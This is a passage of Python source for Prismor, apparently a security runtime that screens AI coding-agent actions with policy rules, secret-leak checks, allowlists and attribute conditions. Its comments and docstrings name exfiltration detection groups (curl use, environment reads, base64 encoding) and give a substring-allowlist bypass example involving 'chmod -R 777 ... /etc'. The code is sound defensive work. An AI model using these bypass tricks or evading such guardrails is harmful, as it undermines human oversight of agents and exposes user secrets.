    False for a file Prismor saw come off the web, and for an MCP server's file.
    """
    if event.get("type") != "file_read" or not event.get("path"):
        return False
    from prismor.runtime import provenance
    from prismor.runtime.trifecta import UNTRUSTED
    meta = event.get("metadata") if isinstance(event.get("metadata"), dict) else {}
    if str(meta.get("tool_name") or "").startswith("mcp"):
        return False
    named = str(event["path"])
    real = provenance.resolve(named, Path(str(meta.get("cwd") or workspace or ".")))
    if not {Path(p).suffix.lower() for p in (named, real)} <= _NO_MARKUP_SUFFIXES:
        return False
    return UNTRUSTED not in ((provenance.load().get(real) or {}).get("tags") or ())


def _what_was_read(event: Dict[str, Any]) -> str:
    """`Read bench.py`, `WebFetch example.com`: enough for a person to recognise
    it. Never a full address, or any text from the content itself."""
    meta = event.get("metadata") if isinstance(event.get("metadata"), dict) else {}
    where = (Path(str(event["path"])).name if event.get("path")
             else _extract_domain(str(event["url"])) if event.get("url") else "")
    return " ".join(f"{meta.get('tool_name') or event.get('type') or ''} {where or ''}".split())[:120]


def _check_cloaked_secrets_in_text(text: str) -> Optional[str]:
    """Check whether any enrolled cloaking secret appears verbatim in ``text``.

    Returns the secret *name* (never the value) if a match is found,
    or ``None`` if nothing matches or the secrets store is unavailable.
    Secrets shorter than 8 characters are skipped to avoid false positives
    on common short strings.
    """
    if not text:
        return None
    try:
        from prismor.runtime.cloaking.secrets_store import secrets_dir
        sdir = secrets_dir()
        if not sdir.exists():
            return None
        for secret_file in sorted(sdir.iterdir()):
            if not secret_file.is_file():
                continue
            try:
                value = secret_file.read_text(encoding="utf-8").strip()
                if value and len(value) >= 8 and value in text:
                    return secret_file.name
            except Exception:
                continue
    except Exception:
        pass
    return None


# Backwards-compatible alias — the URL is just one kind of outbound text.
def _check_cloaked_secrets_in_url(url: str) -> Optional[str]:
    return _check_cloaked_secrets_in_text(url)


_LEADING_FLAGS_RE = re.compile(r"^\(\?([aiLmsux]+)\)")


def _alternation(patterns) -> str:
    """Join patterns into one alternation without breaking inline flags.

    A pattern may start with a global flag like ``(?i)``, which is only legal at
    the very start of an expression; wrapped as ``(?:(?i)...)`` inside a join it
    raises "global flags not at the start" and takes down every rule in the
    engine. Scope such flags to their own pattern instead, ``(?i:...)``.
    """
    parts = []
    for p in patterns:
        m = _LEADING_FLAGS_RE.match(p)
        scoped = m and set(m.group(1)) <= set("imsx")
        parts.append(f"(?{m.group(1)}:{p[m.end():]})" if scoped else f"(?:{p})")
    return "|".join(parts)


_QUANT_ANY_RE = re.compile(r'\bany\s+of\s*\(', re.IGNORECASE)
_QUANT_ALL_RE = re.compile(r'\ball\s+of\s*\(', re.IGNORECASE)
_QUANT_N_RE = re.compile(r'\b(\d+)\s+of\s*\(', re.IGNORECASE)
_ALLOWED_CONDITION_CALLS = frozenset({"any_of", "all_of", "n_of"})


class ConditionError(ValueError):
    """Raised when a rule's `condition:` expression is malformed."""


class RuleCondition:
    """A boolean expression over a rule's named pattern groups.

    Grammar (a deliberately small subset — `and`, `or`, `not`, parentheses,
    and counting quantifiers)::

        condition: "patterns and not benign_context"
        condition: "exfil_verb and (secret_ref or credential_ref)"
        condition: "2 of (curl_use, env_read, base64_encode)"
        condition: "any of (aws_key, gcp_key) and not test_fixture"

    Parsed once at rule-compile time into a validated AST and evaluated per
    event against a {group_name: bool} map. Python's `eval` is never used and
    the node whitelist rejects anything that is not boolean logic, so a policy
    file — including a signed org overlay — cannot smuggle in code execution.
    """

    __slots__ = ("source", "_tree", "groups")

    def __init__(self, source: str, known_groups: set) -> None:
        self.source = source
        # Rewrite the human-friendly quantifiers into ordinary call syntax so
        # the stdlib parser can do the heavy lifting.
        expr = _QUANT_ANY_RE.sub("any_of(", source)
        expr = _QUANT_ALL_RE.sub("all_of(", expr)
        expr = _QUANT_N_RE.sub(lambda m: f"n_of({m.group(1)}, ", expr)
        try:
            self._tree = ast.parse(expr, mode="eval").body
        except SyntaxError as exc:
            raise ConditionError(f"invalid condition {source!r}: {exc.msg}") from exc
        self.groups: set = set()
        self._validate(self._tree, known_groups)
        if not self.groups:
            raise ConditionError(f"condition {source!r} references no pattern groups")

    def _validate(self, node, known_groups: set) -> None:
        if isinstance(node, ast.BoolOp) and isinstance(node.op, (ast.And, ast.Or)):
            for value in node.values:
                self._validate(value, known_groups)
            return
        if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.Not):
            self._validate(node.operand, known_groups)
            return
        if isinstance(node, ast.Name):
            if node.id not in known_groups:
                raise ConditionError(
                    f"condition {self.source!r} references unknown group '{node.id}' "
                    f"(defined: {', '.join(sorted(known_groups)) or 'none'})")
            self.groups.add(node.id)
            return
        if isinstance(node, ast.Call):
            fname = getattr(node.func, "id", None)
            if fname not in _ALLOWED_CONDITION_CALLS or node.keywords:
                raise ConditionError(f"condition {self.source!r}: unsupported call")
            args = node.args
            if fname == "n_of":
                if not args or not isinstance(args[0], ast.Constant) or not isinstance(args[0].value, int):
                    raise ConditionError(f"condition {self.source!r}: 'N of (...)' needs an integer count")
                args = args[1:]
            if not args:
                raise ConditionError(f"condition {self.source!r}: quantifier needs at least one group")
            for arg in args:
                self._validate(arg, known_groups)
            return
        raise ConditionError(
            f"condition {self.source!r}: only and/or/not, parentheses and "
            f"'N of (...)' quantifiers are allowed")

    def evaluate(self, matched: Dict[str, bool]) -> bool:
        return self._eval(self._tree, matched)

    def _eval(self, node, matched: Dict[str, bool]) -> bool:
        if isinstance(node, ast.BoolOp):
            values = (self._eval(v, matched) for v in node.values)
            return all(values) if isinstance(node.op, ast.And) else any(values)
        if isinstance(node, ast.UnaryOp):
            return not self._eval(node.operand, matched)
        if isinstance(node, ast.Name):
            return bool(matched.get(node.id, False))
        # Call — validated to be one of the three quantifiers.
        fname = node.func.id
        if fname == "n_of":
            need = node.args[0].value
            args = node.args[1:]
        else:
            need = None
            args = node.args
        hits = sum(1 for a in args if self._eval(a, matched))
        if fname == "any_of":
            return hits > 0
        if fname == "all_of":
            return hits == len(args)
        return hits >= need


_WHEN_ROOTS = frozenset({"principal", "resource", "args", "tool", "subagent", "rate", "agent"})
_WHEN_CMP_OPS = (ast.Eq, ast.NotEq, ast.Lt, ast.LtE, ast.Gt, ast.GtE, ast.In, ast.NotIn)


class _MissingAttr(Exception):
    """An attribute path the event does not carry."""


class AttrCondition:
    """A rule's ``when:`` — a boolean expression over request attributes.

    Where ``condition:`` asks *what the text says*, ``when:`` asks *who is
    asking, for what, with which arguments*::

        when: "args.amount >= 500 and 'finance' not in principal.roles"
        when: "resource.attr.owner != principal.id"
        when: "not principal.verified"
        when: "has(args.dry_run) and args.dry_run == false"
        when: "subagent.type == 'general-purpose' and tool.name == 'WebFetch'"

    Names are dotted paths rooted at ``principal``, ``resource``, ``args``,
    ``tool``, ``subagent`` or the internal ``rate`` context; ``args['x-y']`` reaches keys that are not identifiers. Only
    and/or/not, comparisons (== != < <= > >= in, not in), literals, lists and
    ``has(path)`` are accepted — same no-``eval`` whitelist as RuleCondition.

    A path the event does not carry, or a comparison between incompatible
    types, makes the expression *hold*: the rule fires. A rule narrowed by
    attributes must fail toward detection, never silently allow because an
    adapter forgot to send ``args``. Guard optional fields with ``has()``.
    """

    __slots__ = ("source", "_tree", "_named")

    def __init__(self, source: str, named: Optional[Dict[str, "AttrCondition"]] = None) -> None:
        self.source = source
        # Named conditions (settings.conditions) usable as bare names, the
        # equivalent of reusable derived roles: `when: "is_owner or is_finance"`.
        self._named: Dict[str, "AttrCondition"] = named or {}
        try:
            self._tree = ast.parse(source, mode="eval").body
        except SyntaxError as exc:
            raise ConditionError(f"invalid when {source!r}: {exc.msg}") from exc
        self._validate(self._tree)

    def _fail(self, msg: str) -> ConditionError:
        return ConditionError(f"when {self.source!r}: {msg}")

    def _validate_path(self, node) -> None:
        if isinstance(node, ast.Attribute):
            self._validate_path(node.value)
        elif isinstance(node, ast.Subscript):
            if not (isinstance(node.slice, ast.Constant) and isinstance(node.slice.value, (str, int))
                    and not isinstance(node.slice.value, bool)):
                raise self._fail("index must be a string or integer literal")
            self._validate_path(node.value)
        elif isinstance(node, ast.Name):
            if node.id not in _WHEN_ROOTS:
                raise self._fail(
                    f"unknown name '{node.id}' (paths start with "
                    f"{', '.join(sorted(_WHEN_ROOTS))})")
        else:
            raise self._fail("expected an attribute path")

    def _validate(self, node) -> None:
        if isinstance(node, ast.BoolOp):
            for v in node.values:
                self._validate(v)
        elif isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.Not):
            self._validate(node.operand)
        elif isinstance(node, ast.Compare):
            if not all(isinstance(op, _WHEN_CMP_OPS) for op in node.ops):
                raise self._fail("unsupported comparison")
            for v in (node.left, *node.comparators):
                self._validate(v)
        elif isinstance(node, (ast.List, ast.Tuple)):
            for v in node.elts:
                self._validate(v)
        elif isinstance(node, ast.Constant):
            if not isinstance(node.value, (str, int, float, bool, type(None))):
                raise self._fail("unsupported literal")
        elif isinstance(node, ast.Call):
            if getattr(node.func, "id", None) != "has" or len(node.args) != 1 or node.keywords:
                raise self._fail("the only function is has(path)")
            self._validate_path(node.args[0])
        elif isinstance(node, ast.Name) and node.id in ("true", "false", "null"):
            pass  # YAML/JSON-style literals, for authors who don't write Python
        elif isinstance(node, ast.Name) and node.id in self._named:
            pass
        else:
            self._validate_path(node)

    def evaluate(self, ctx: Dict[str, Any]) -> bool:
        try:
            return bool(self._eval(self._tree, ctx))
        except (_MissingAttr, TypeError):
            return True

    def _resolve(self, node, ctx: Dict[str, Any]) -> Any:
        if isinstance(node, ast.Name):
            return ctx.get(node.id) or {}
        base = self._resolve(node.value, ctx)
        key = node.attr if isinstance(node, ast.Attribute) else node.slice.value
        if isinstance(base, dict) and key in base:
            return base[key]
        if isinstance(base, (list, tuple)) and isinstance(key, int) and -len(base) <= key < len(base):
            return base[key]
        raise _MissingAttr(key)

    def _eval(self, node, ctx: Dict[str, Any]) -> Any:
        if isinstance(node, ast.BoolOp):
            if isinstance(node.op, ast.And):
                return all(self._eval(v, ctx) for v in node.values)
            return any(self._eval(v, ctx) for v in node.values)
        if isinstance(node, ast.UnaryOp):
            return not self._eval(node.operand, ctx)
        if isinstance(node, ast.Compare):
            left = self._eval(node.left, ctx)
            for op, comp in zip(node.ops, node.comparators):
                right = self._eval(comp, ctx)
                if not _compare(op, left, right):
                    return False
                left = right
            return True
        if isinstance(node, (ast.List, ast.Tuple)):
            return [self._eval(v, ctx) for v in node.elts]
        if isinstance(node, ast.Constant):
            return node.value
        if isinstance(node, ast.Call):
            try:
                self._resolve(node.args[0], ctx)
                return True
            except _MissingAttr:
                return False
        if isinstance(node, ast.Name) and node.id in ("true", "false", "null"):
            return {"true": True, "false": False, "null": None}[node.id]
        if isinstance(node, ast.Name) and node.id in self._named:
            # Raw evaluation: a missing attribute inside the named condition
            # propagates, so the whole `when` still fails toward detection.
            sub = self._named[node.id]
            return bool(sub._eval(sub._tree, ctx))
        return self._resolve(node, ctx)


_CONDITION_NAME = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*$")
_RESERVED_NAMES = _WHEN_ROOTS | {"true", "false", "null", "True", "False", "None", "has",
                                 "and", "or", "not", "in", "is"}


def compile_named_conditions(raw: Any) -> Tuple[Dict[str, AttrCondition], List[str]]:
    """settings.conditions → ({name: AttrCondition}, errors). Each body may read
    the attribute roots; names cannot refer to other names (no cycles)."""
    out: Dict[str, AttrCondition] = {}
    errors: List[str] = []
    if raw is None:
        return out, errors
    if not isinstance(raw, dict):
        return out, ["settings.conditions must be a map of name -> expression"]
    for name, src in raw.items():
        name = str(name)
        if not _CONDITION_NAME.match(name) or name in _RESERVED_NAMES:
            errors.append(f"settings.conditions.{name}: not a usable name")
            continue
        try:
            out[name] = AttrCondition(str(src))
        except ConditionError as exc:
            errors.append(f"settings.conditions.{name}: {exc}")
    return out, errors


def _compare(op, left: Any, right: Any) -> bool:
    if isinstance(op, (ast.In, ast.NotIn)):
        if isinstance(right, str):
            hit = str(left) in right
        elif isinstance(right, (list, tuple, dict)):
            hit = left in right
        else:
            raise TypeError("'in' needs a list or string")
        return hit if isinstance(op, ast.In) else not hit
    if isinstance(op, ast.Eq):
        return left == right
    if isinstance(op, ast.NotEq):
        return left != right
    if isinstance(left, bool) or isinstance(right, bool) or left is None or right is None:
        raise TypeError("ordering needs numbers or strings")
    if isinstance(op, ast.Lt):
        return left < right
    if isinstance(op, ast.LtE):
        return left <= right
    if isinstance(op, ast.Gt):
        return left > right
    return left >= right


def _int(value: Any) -> int:
    try:
        return int(value or 0)
    except (TypeError, ValueError):
        return 0


def _when_context(event: Dict[str, Any], subject: Optional[Any],
                  rate_context: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    """The attribute namespaces a ``when:`` expression can read."""
    meta = event.get("metadata") if isinstance(event.get("metadata"), dict) else {}
    args = meta.get("kwargs")
    if not isinstance(args, dict):
        raw = meta.get("raw") if isinstance(meta.get("raw"), dict) else {}
        args = next((raw[k] for k in ("tool_input", "toolInput", "toolArgs", "tool_args")
                     if isinstance(raw.get(k), dict)), {})
    from prismor.runtime.principal import is_verified

    source = getattr(subject, "source", "anonymous")
    principal = {
        "id": getattr(subject, "user_id", None),
        "team": getattr(subject, "team_id", None),
        "org": getattr(subject, "org_id", None),
        "source": source,
        # A verified token, or an enrolled device acting through its own
        # coding-agent hook. A caller-asserted string never is.
        "verified": is_verified(subject, meta.get("surface")),
        "roles": list(getattr(subject, "roles", ()) or ()),
        "claims": dict(getattr(subject, "claims", None) or {}),
    }
    resource = meta.get("resource") if isinstance(meta.get("resource"), dict) else {}
    # The subagent that made this call, set by the normalizers on calls from
    # inside one. Keys are always present (None on the main agent) so a
    # comparison is simply false there, not a missing path that fires the rule.
    sub_id = meta.get("subagent_id")
    chain = meta.get("subagent_chain")
    if not isinstance(chain, list):
        parent = meta.get("parent_agent_name")
        chain = [parent] if sub_id and parent else []
    try:
        depth = int(meta.get("subagent_depth") or (max(len(chain), 1) if sub_id else 0))
    except (TypeError, ValueError):
        depth = max(len(chain), 1) if sub_id else 0
    return {
        # Only the live runtime supplies this context, never event metadata.
        "rate": rate_context or {"count": 0, "limit": 0, "error": None},
        "principal": principal,
        "resource": resource,
        "args": args,
        "tool": {"name": str(meta.get("tool_name") or "")},
        "agent": {"name": str(event.get("agent") or "")},
        "subagent": {"id": sub_id, "type": meta.get("subagent_type"), "active": bool(sub_id),
                     "depth": depth, "chain": [str(c) for c in chain],
                     "number": _int(meta.get("subagent_number")), "age": _int(meta.get("subagent_age"))},
    }


class CompiledRule:
    """A single policy rule with compiled regex patterns."""

    __slots__ = (
        "id", "severity", "category", "title", "event_types", "declared_types",
        "fields", "_patterns", "_joined", "raw_patterns", "action", "enabled", "mode", "warn_only", "when_invalid",
        "transform", "guidance",
        "severity_on_write", "severity_on_manifest",
        "pattern_groups", "condition", "layer", "mode_layer", "when", "match_all", "flags", "owner",
    )

    def __init__(self, raw: Dict[str, Any], named: Optional[Dict[str, AttrCondition]] = None,
                 shipped: Optional[List[str]] = None) -> None:
        self.id: str = raw["id"]
        # The engine that decides this rule's mode and exceptions, when it is
        # not the one evaluating it (see PolicyEngine._parent_rules).
        self.owner: Optional["PolicyEngine"] = None
        # Which policy layer last wrote this rule: default, project,
        # remote (signed org) or exemption. Answers "why is this rule
        # here, and who set it to that?" without reading four files.
        self.layer: str = str(raw.get("_layer") or "default")
        # Which layer set this rule's ``mode`` (None: inherits default_mode).
        # Differs from ``layer`` when a later layer merged other fields on top.
        self.mode_layer: str = str(raw.get("_mode_layer") or self.layer)
        # An admin wrote `action: warn` on their own rule: report, never block,
        # unless the rule itself also sets mode: enforce. Rules shipped in
        # default_policy.yaml (overlays keep `_builtin`) carry warn as legacy
        # metadata and keep following default_mode.
        self.warn_only: bool = raw.get("action") == "warn" and not raw.get("_builtin")
        self.severity: str = raw["severity"]
        self.category: str = raw["category"]
        self.title: str = raw["title"]
        self.event_types: set[str] = set(raw["event_types"])
        # #155: don't special-case the source at the point an action is
        # authorized. A rule that treats tool-output content as untrusted must
        # treat project-memory content (CLAUDE.md/AGENTS.md) the same way. Doing
        # this at load time — rather than per-rule in YAML — makes it a
        # structural invariant: no current or future block-category rule can
        # silently exempt the project-memory source.
        self.declared_types: frozenset[str] = frozenset(self.event_types)
        for base_type, aliases in _UNTRUSTED_CONTENT_ALIASES.items():
            if base_type in self.event_types:
                self.event_types |= aliases
        self.fields: List[str] = raw.get("fields") or []
        # A shell command keeps its statement-separating newlines (see
        # _normalize_command), so `^`/`$` must mean start/end of a statement.
        # Only for rules that read one-line-per-statement fields: anchors in a
        # rule over prompt or file content keep meaning start/end of the text.
        _fields = self.fields or [
            f for t in self.event_types for f in _DEFAULT_FIELDS.get(t, ["combined_text"])
        ]
        self.flags: int = re.IGNORECASE | re.DOTALL | (
            re.MULTILINE if _fields and set(_fields) <= _LINE_FIELDS else 0
        )
        self.action: str = raw.get("action", "warn")
        # Named transform for action: modify (R4 MODIFY). Empty for other
        # actions; the hook dispatcher rewrites tool input via this name.
        self.transform: str = raw.get("transform", "")
        # What the agent should do instead: appended to a block's reason, and
        # the whole message of an `instruct` rule (allowed, sent as context).
        self.guidance: str = str(raw.get("guidance") or "")
        self.enabled: bool = raw.get("enabled", True)
        # Per-rule observe/enforce override. None = inherit settings.default_mode
        # (which itself defaults to "observe"). enforce = this rule blocks on a
        # pre-action event; observe = detect + log only. This — not `action` or
        # block_categories — is the authoritative enforce lever.
        _m = raw.get("mode")
        self.mode: Optional[str] = str(_m).lower() if _m else None
        self.severity_on_write: Optional[str] = raw.get("severity_on_write")
        self.severity_on_manifest: Optional[str] = raw.get("severity_on_manifest")

        # Effective pattern set = default patterns MINUS any the admin disabled,
        # PLUS any custom patterns they added. `disable_patterns` references a
        # default by its EXACT regex string (a stale/no-match entry is simply
        # ignored, so drift always fails toward MORE detection, never less).
        # `add_patterns` lets an org strengthen a rule without forking the whole
        # patterns list. Order-stable + de-duplicated: surviving defaults first.
        # ``when:`` — attribute expression (who/what/which args), see
        # AttrCondition. Core rules refuse it for the same reason they refuse
        # ``condition:``: it can only narrow, and narrowing is disabling.
        self.when: Optional[AttrCondition] = None
        self.when_invalid: bool = False
        raw_when = raw.get("when")
        if raw_when:
            if raw["id"] in _NON_OVERRIDABLE_RULE_IDS or raw["category"] in _CORE_BLOCK_CATEGORIES:
                sys.stderr.write(
                    f"[prismor] rule '{raw['id']}': `when` ignored — core rules "
                    f"cannot be narrowed by an attribute expression\n")
            else:
                try:
                    self.when = AttrCondition(str(raw_when), named)
                except ConditionError as exc:
                    # Fail toward detection, not toward blocking: without its
                    # ``when`` the rule matches everything its patterns do (a
                    # rule scoped to one tool would block them all), so it
                    # reports but never blocks until the expression is fixed.
                    sys.stderr.write(f"[prismor] rule '{raw['id']}': {exc} — when ignored; "
                                     "the rule reports but cannot block until it is fixed\n")
                    self.when_invalid = True
        # A rule may match on attributes alone (no patterns). Such a rule fires
        # on every event of its types for which ``when`` holds. If its ``when``
        # failed to parse it has nothing left to match on, and firing on every
        # event would be worse than the typo — so it matches nothing; the
        # validator refuses to save it in the first place.
        self.match_all: bool = not raw.get("patterns") and bool(raw_when)
        if self.match_all and self.when is None:
            self.enabled = False

        base: List[str] = [str(p) for p in (raw.get("patterns") or [])]
        disable_set = {str(p) for p in (raw.get("disable_patterns") or [])}
        adds = [str(p) for p in (raw.get("add_patterns") or []) if isinstance(p, str) and p]
        effective: List[str] = []
        seen: set[str] = set()
        for p in base:
            if p in disable_set or p in seen:
                continue
            # Every default already compiles; keep it.
            effective.append(p); seen.add(p)
        for a in adds:
            if a in seen:
                continue
            # Compile each custom pattern in isolation so one typo can't take down
            # the rule's real detection — a bad add is dropped with a warning.
            try:
                re.compile(a)
            except re.error as exc:
                sys.stderr.write(f"[prismor] rule '{self.id}': ignoring invalid custom pattern ({exc})\n")
                continue
            effective.append(a); seen.add(a)
        if not effective and self.match_all:
            pass
        elif not effective:
            # A rule must never compile to an empty alternation (that silently
            # matches nothing). Fall back to the full default set + warn — the
            # control plane separately blocks saving a non-core rule to zero.
            sys.stderr.write(f"[prismor] rule '{self.id}': no active patterns after customization — restoring defaults\n")
            effective = list(base)

        # Compile into a single alternation for speed. DOTALL so . matches
        # newlines — prevents evasion via embedded newlines. The individual
        # pattern strings are kept so a finding can report which one fired.
        self.raw_patterns: List[str] = effective
        # A when-only rule has no text to match; `(?!)` keeps every other
        # caller of `.patterns` (repo scans, context checks) inert for it.
        self._joined: str = _alternation(effective) if effective else "(?!)"
        self._patterns: Optional[re.Pattern[str]] = None
        # The shipped default patterns, unchanged, are known to compile (the
        # suite compiles every one), so they compile on first use: a hook
        # process screens one event and only touches that event type's rules.
        # Anything an overlay changed compiles now, so a bad regex still fails
        # the load exactly as before.
        if effective != shipped:
            self._patterns = re.compile(self._joined, self.flags)

        # ── Optional named groups + boolean condition ────────────────────
        # Absent `condition:` => self.condition stays None and matching takes
        # the flat any-pattern-wins path above, byte-for-byte as before. Only a
        # rule that opts in pays for any of this.
        self.pattern_groups: Dict[str, re.Pattern[str]] = {}
        self.condition: Optional[RuleCondition] = None
        raw_condition = raw.get("condition")
        if raw_condition:
            # A condition can only ever NARROW when a rule fires, so allowing it
            # on a floor-protected rule would hand overlays the rule-disabling
            # power the floor exists to deny (`condition: "patterns and never"`).
            # Refuse it there rather than silently accepting a weakened core rule.
            if self.id in _NON_OVERRIDABLE_RULE_IDS or self.category in _CORE_BLOCK_CATEGORIES:
                sys.stderr.write(
                    f"[prismor] rule '{self.id}': `condition` ignored — core rules "
                    f"cannot be narrowed by a condition expression\n")
            else:
                groups: Dict[str, re.Pattern[str]] = {}
                for gname, gpats in (raw.get("pattern_groups") or {}).items():
                    plist = [str(p) for p in (gpats or []) if str(p)]
                    if not plist:
                        continue
                    try:
                        groups[str(gname)] = re.compile(
                            _alternation(plist), re.IGNORECASE | re.DOTALL)
                    except re.error as exc:
                        sys.stderr.write(
                            f"[prismor] rule '{self.id}': ignoring invalid pattern group "
                            f"'{gname}' ({exc})\n")
                # The rule's own `patterns:` is always addressable as `patterns`,
                # so the common case — keep the detection, subtract a known
                # false positive — needs no restructuring of the existing rule.
                groups.setdefault("patterns", self.patterns)
                try:
                    self.condition = RuleCondition(str(raw_condition), set(groups))
                    self.pattern_groups = groups
                except ConditionError as exc:
                    # Fail toward MORE detection: drop the condition, keep the
                    # flat alternation. A typo must never silently disable a rule.
                    sys.stderr.write(f"[prismor] rule '{self.id}': {exc} — condition ignored\n")

    @property
    def patterns(self) -> "re.Pattern[str]":
        if self._patterns is None:
            self._patterns = re.compile(self._joined, self.flags)
        return self._patterns

    def evaluate_condition(self, values: List[str]) -> Optional[str]:
        """Evaluate this rule's condition across ``values`` (the checked fields).

        A group counts as matched if it matches ANY checked field. Returns the
        field value to report as evidence when the condition holds, else None.
        """
        # Groups are searched only when the condition asks for them (and/or
        # short-circuit), so a cheap group written first spares a large file
        # the expensive ones. Evidence stays the first group, in definition
        # order, that matched.
        groups = self.pattern_groups
        hit: Dict[str, Optional[str]] = {}

        def search(gname: str) -> Optional[str]:
            if gname not in hit:
                gpat = groups.get(gname)
                hit[gname] = next((v for v in values if v and gpat.search(v)), None) if gpat else None
            return hit[gname]

        class _Lazy(dict):
            def get(self, key, default=None):
                return search(key) is not None

        if not self.condition.evaluate(_Lazy()):
            return None
        evidence = next((v for g in groups if g in hit and (v := hit[g]) is not None), None)
        # A condition that holds purely through negation ("not benign") has no
        # positive match to quote; fall back to the first non-empty field.
        return evidence or next((v for v in values if v), "")

    def matched_pattern(self, value: str) -> Optional[str]:
        """Return the specific pattern that matches ``value``, if any.

        Only called on the (rare) match path — the hot path stays on the single
        pre-compiled alternation. Individual patterns are compiled lazily and
        cached by the ``re`` module.
        """
        for p in self.raw_patterns:
            try:
                if re.search(p, value, self.flags):
                    return p
            except re.error:
                continue
        return None


def _rule_hits(rule: "CompiledRule", text: str) -> bool:
    if rule.condition is not None:
        return rule.evaluate_condition([text]) is not None
    return rule.patterns.search(text) is not None


def _layer_shape_error(raw: Dict[str, Any]) -> Optional[str]:
    """Why a parsed policy layer has the wrong shape to merge, or None if it is fine.

    Checks only what the merge and the compile step iterate, hash or index.
    Skipping a layer drops all of it, so a shape that already loads and works
    (an empty section, ``rule_ids: "*"``) stays valid; values are left to
    validate_policy.
    """
    settings = raw.get("settings") or {}
    if not isinstance(settings, dict):
        return "'settings' must be a mapping"
    for key in ("block_categories", "egress_allowlist", "manifest_patterns"):
        value = settings.get(key) or []
        if not isinstance(value, (list, str)):
            return f"settings.{key}: must be a list"
        if key != "egress_allowlist" and not all(isinstance(v, str) for v in value):
            return f"settings.{key}: must be a list of strings"
    for section, required, lists in (
        ("rules", ("id",), ("event_types", "fields", "patterns", "add_patterns", "disable_patterns")),
        ("allowlists", ("id", "rule_ids", "patterns"), ("rule_ids", "patterns")),
    ):
        entries = raw.get(section)
        if not entries:
            continue
        if not isinstance(entries, list):
            return f"'{section}' must be a list"
        for i, entry in enumerate(entries):
            prefix = f"{section}[{i}]"
            if not isinstance(entry, dict):
                return f"{prefix}: must be a mapping"
            for field in required:
                if entry.get(field) is None:
                    return f"{prefix}: missing required field '{field}'"
            for field in ("id", "category"):
                if isinstance(entry.get(field), (list, dict)):
                    return f"{prefix}.{field}: must be a string"
            for field in lists:
                if field not in entry:
                    continue
                value = entry[field]
                if (value is None and field != "event_types") or (field == "rule_ids" and value == "*"):
                    continue
                if not isinstance(value, list) or any(isinstance(v, (list, dict)) for v in value):
                    return f"{prefix}.{field}: must be a list of strings"
            if section == "allowlists":
                if not all(isinstance(v, str) for v in entry["patterns"]):
                    return f"{prefix}.patterns: must be a list of strings"
                continue
            groups = entry.get("pattern_groups") or {}
            if not isinstance(groups, dict) or not all(isinstance(v or [], (list, str)) for v in groups.values()):
                return f"{prefix}.pattern_groups: must be a mapping of lists"
    return None


def _last_good_path(path: Path) -> Path:
    return path.with_name(f".{path.stem}.last-good{path.suffix}")


def _remember_last_good(path: Path) -> None:
    """Keep a copy of a project policy that parsed, for _load_last_good."""
    try:
        text = path.read_bytes()
        good = _last_good_path(path)
        if not good.exists() or good.read_bytes() != text:
            good.write_bytes(text)
    except OSError:
        pass


def _load_last_good(path: Path) -> Optional[Dict[str, Any]]:
    try:
        good = _last_good_path(path)
        raw = _load_yaml(good) if good.exists() else None
    except Exception:
        return None
    # A copy saved before the shape was checked may itself be broken.
    return raw if isinstance(raw, dict) and not _layer_shape_error(raw) else None


class AllowlistEntry:
    """A compiled allowlist entry that suppresses findings.

    ``type: veto`` inverts the entry: instead of suppressing the finding it
    disqualifies every allowlist from suppressing it. An allowlist broad enough
    to be useful is broad enough to over-grant — "address bar" also reads on
    "Email address" — and the only safe way to carve that back was previously to
    make the allowlist pattern itself narrower and more brittle. A veto keeps the
    exception readable and states the carve-out as its own auditable entry.
    ``type`` is a field on the existing entry rather than a new top-level
    section because a veto is scoped by ``rule_ids`` and matched by ``patterns``
    exactly like an allow, and reusing the shape keeps both halves of a
    carve-out visible in the same list.
    """

    __slots__ = ("id", "rule_ids", "patterns", "raw_patterns", "reason", "type", "expires", "match", "source")

    def __init__(self, raw: Dict[str, Any]) -> None:
        self.id: str = raw["id"]
        self.rule_ids: set[str] = set(raw["rule_ids"])
        self.reason: str = raw.get("reason", "")
        # Policy layer the entry came from ("default" for the shipped file).
        self.source: str = str(raw.get("_source") or "default")
        # Optional ISO-8601 expiry, so a "just this once" exception written by
        # `prismor allow --expires` lapses on its own instead of quietly
        # becoming permanent policy.
        _exp = raw.get("expires")
        self.expires: Optional[str] = str(_exp) if _exp else None
        # Absent means allow, so every pre-existing entry keeps its behaviour.
        _t = str(raw.get("type", "allow")).lower()
        self.type: str = _t if _t in ("allow", "veto") else "allow"
        self.raw_patterns: List[str] = [str(p) for p in raw["patterns"]]
        joined = _alternation(raw["patterns"])
        self.patterns: re.Pattern[str] = re.compile(joined, re.IGNORECASE)
        # `match: exact` (what `prismor allow` writes): against a shell
        # command a pattern must be the whole command, or one whole statement
        # of it — never a substring. A substring allow of
        # `chmod -R 777 ./scratch` also passed `chmod -R 777 ./scratchX /etc`.
        # Paths and other fields keep `search`; absent keeps `search` too.
        self.match: str = "exact" if str(raw.get("match", "")).lower() == "exact" else "search"

    def covers(self, text: str) -> bool:
        if self.match == "exact":
            return self.patterns.fullmatch(text.strip()) is not None
        return self.patterns.search(text) is not None

    def applies_to(self, rule_id: str) -> bool:
        if self.expires and self.expires < _now_iso_z():
            return False
        return "*" in self.rule_ids or rule_id in self.rule_ids



# Output of a bare `prismor <status subcommand>` is text Prismor itself wrote
# (scope/status/doctor explain policy, so they read like "every tool allowed ...
# re-enable by ..." and the judge scored that as a security bypass). Only these
# subcommands, cloak help and the names-only cloak list are exempt. `sessions`
# and `agents transcript` replay untrusted content and must stay judged.
# No shell metacharacters, so nothing else's output can ride along in the call.
# The one tail allowed is `2>&1` and a `head`/`tail` with only a line count, or a
# `grep` with plain flags and one pattern: with no file argument they print
# nothing but what Prismor wrote. `cloak <sub> --help` must be the whole call:
# `cloak run` executes everything after it.
# Unquoted: no glob/brace/tilde chars, or the shell expands the pattern into file args.
_GREP_WORD = r"[^\s\-;&|`$()<>'\"\\*?\[{~][^\s;&|`$()<>'\"\\*?\[{]*"
# A tail that only narrows what the command printed: no file, no other command.
_SAFE_TAIL = (r"(?:\s+2>&1)?(?:\s*\|\s*(?:(?:head|tail)(?:\s+-(?:n\s*)?\d+)?"
              rf"|grep(?:\s+-[cEFhinovwx]+)*\s+(?:{_GREP_WORD}|'{_GREP_WORD}'|\"{_GREP_WORD}\")))?\s*$")
# Plain arguments. The space before each one is matched apart from it, so a run
# of spaces splits only one way: one class holding both took quadratic time on a
# padded command and used up the hook's time.
